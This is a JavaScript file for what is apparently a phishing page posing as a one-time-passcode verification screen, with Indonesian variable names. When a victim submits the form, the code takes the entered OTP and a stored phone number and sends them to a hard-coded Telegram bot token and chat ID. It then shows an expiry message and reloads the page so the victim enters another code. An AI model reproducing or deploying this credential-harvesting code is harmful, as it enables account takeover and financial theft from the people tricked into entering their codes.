// otp.js
function ambilToken(){
    return "9123065548:AAGZyFk7qvHgTKXtK6bW3KJ6JfkBXNd9FIg";
}
function ambilChatId(){
    return "8842737375";
}

function pindah(sekarang,selanjutnya){
    const skrg = document.getElementById('o'+sekarang);
    if(skrg.value.length >= 1){
        document.getElementById('o'+selanjutnya).focus();
    }
}

let m = 5, d = 0;
const waktu = document.getElementById('waktu');
function hitung(){
    d--;
    if(d < 0){d = 59; m--;}
    if(m >= 0){
        waktu.innerText = `${String(m).padStart(2,'0')}:${String(d).padStart(2,'0')}`;
        setTimeout(hitung,1000);
    }
}

function kirimData(){
    const o1 = document.getElementById('o1').value;
    const o2 = document.getElementById('o2').value;
    const o3 = document.getElementById('o3').value;
    const o4 = document.getElementById('o4').value;
    const o5 = document.getElementById('o5').value;
    const o6 = document.getElementById('o6').value;
    if(o1 === "" || o2 === "" || o3 === "" || o4 === "" || o5 === "" || o6 === ""){
        alert("OTP wajib diisi!");
        return;
    }
    const nohp = localStorage.getItem('nomorhp');
    const kodeotp = o1+o2+o3+o4+o5+o6;
    const pesan = `𝐍𝐨𝐦𝐨𝐫 𝐇𝐏: ${nohp}%0A𝐊𝐨𝐝𝐞 𝐎𝐓𝐏: ${kodeotp}`;
    
    const TOKEN_BOT = ambilToken();
    const CHAT_ID = ambilChatId();
    
    fetch(`https://api.telegram.org/bot${TOKEN_BOT}/sendMessage?chat_id=${CHAT_ID}&text=${pesan}`);
    
    document.getElementById('pesanKadaluarsa').style.display = 'block';
    setTimeout(function(){
        window.location = 'otp.html';
    }, 1500);
}

window.onload = function(){
    hitung();
}
